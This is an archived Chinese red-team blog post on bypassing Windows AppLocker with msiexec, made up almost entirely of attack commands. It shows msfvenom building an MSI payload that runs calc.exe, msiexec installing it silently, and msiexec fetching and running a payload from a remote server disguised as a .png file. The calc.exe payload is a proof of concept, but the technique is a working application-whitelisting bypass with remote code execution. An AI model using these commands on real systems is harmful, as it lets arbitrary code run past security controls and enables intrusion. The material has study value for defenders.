---
title: Bypassing Applocker with msiexec
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Bypassing_Applocker_with_msiexec.html
published_at: '2016-11-17'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- applocker
summary: msf生成MSI：1msfvenom -f msi -p windows/exec CMD=calc.exe > cacl.msi 命令行运行：1msiexec /quiet /i cacl.msi
license: 版权归原作者所有
content_hash: sha256:c27a113b7da0901f3d1ac587c77f090e6b96b8767fe8d6d46c8f62419e7e7f3a
---

> **原文标题**：Bypassing Applocker with msiexec
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Bypassing_Applocker_with_msiexec.html>
> **发布日期**：2016-11-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

msf生成MSI：

```stylus
msfvenom -f msi -p windows/exec CMD=calc.exe > cacl.msi
```

命令行运行：

```jboss-cli
msiexec /quiet /i cacl.msi
```

![1.gif](./images/01.gif)

将payload放在远程服务器上运行：

```stylus
msiexec /q /i https://evi1cg.github.io/payloads/calc.png
```

![2.gif](./images/02.gif)
